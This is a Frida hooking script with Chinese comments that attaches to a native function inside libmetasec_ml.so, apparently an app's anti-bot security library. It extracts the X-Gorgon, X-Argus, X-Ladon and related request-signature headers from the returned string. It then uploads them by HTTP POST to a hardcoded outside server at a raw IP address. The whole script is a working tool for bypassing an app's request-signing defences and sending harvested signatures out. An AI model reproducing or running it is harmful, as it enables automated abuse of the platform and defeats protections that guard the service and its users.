const soName = "libmetasec_ml.so";
const targetFuncAddrs = [0x2800FC];
const SERVER_URL = "http://39.106.63.186/receive.php";

// 使用 Java 层的网络请求发送数据
function uploadDataNative(jsonData) {
    Java.perform(function () {
        try {
            var URL = Java.use("java.net.URL");
            var HttpURLConnection = Java.use("java.net.HttpURLConnection");
            var Scanner = Java.use("java.util.Scanner");
            var String = Java.use("java.lang.String");

            var url = URL.$new(SERVER_URL);
            var conn = Java.cast(url.openConnection(), HttpURLConnection);

            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            conn.setConnectTimeout(5000);

            var postData = "data=" + encodeURIComponent(JSON.stringify(jsonData));
            var os = conn.getOutputStream();
            os.write(String.$new(postData).getBytes());
            os.flush();
            os.close();

            var responseCode = conn.getResponseCode();
            if (responseCode == 200) {
                console.log("[✅ 上传成功] 服务器返回码: 200");
            } else {
                console.log("[❌ 上传失败] 响应码: " + responseCode);
            }
            conn.disconnect();
        } catch (err) {
            console.log("[!] Java 层发送异常: " + err);
        }
    });
}

function hookMultipleFunctions() {
    const module = Process.findModuleByName(soName);
    if (!module) {
        console.log("[!] 找不到模块: " + soName);
        return;
    }

    const baseAddr = module.base;
    targetFuncAddrs.forEach(offset => {
        const funcPtr = baseAddr.add(offset);

        Interceptor.attach(funcPtr, {
            onLeave: function(retval) {
                try {
                    let retStr = retval.readCString();
                    if (!retStr) return;

                    let data = {};
                    const fields = ["Argus", "Gorgon", "Helios", "Khronos", "Ladon", "Medusa"];
                    fields.forEach(field => {
                        let reg = new RegExp("X-" + field + "\\s*([^\\n]+)");
                        let match = retStr.match(reg);
                        console.log(match)
                        data[field.toLowerCase()] = match ? match[1].trim() : "";
                    });

                    if (data.gorgon) {
                        console.log("\n----------------------------------------");
                        console.log("[+] 截获数据，准备上传...");
                        // 注意：为了不阻塞 UI 线程，建议在新线程中运行请求
                        // 这里简单处理，如果 App 卡顿，建议配合 Java.scheduleOnMainThread 使用
                        uploadDataNative(data);
                    }
                } catch (e) {
                    console.log("[!] 解析异常: " + e);
                }
            }
        });
        console.log("[*] Hook 成功: " + funcPtr);
    });
}

// 建议增加延迟，确保 Java 环境准备就绪
setTimeout(function() {
    Java.perform(hookMultipleFunctions);
}, 3000);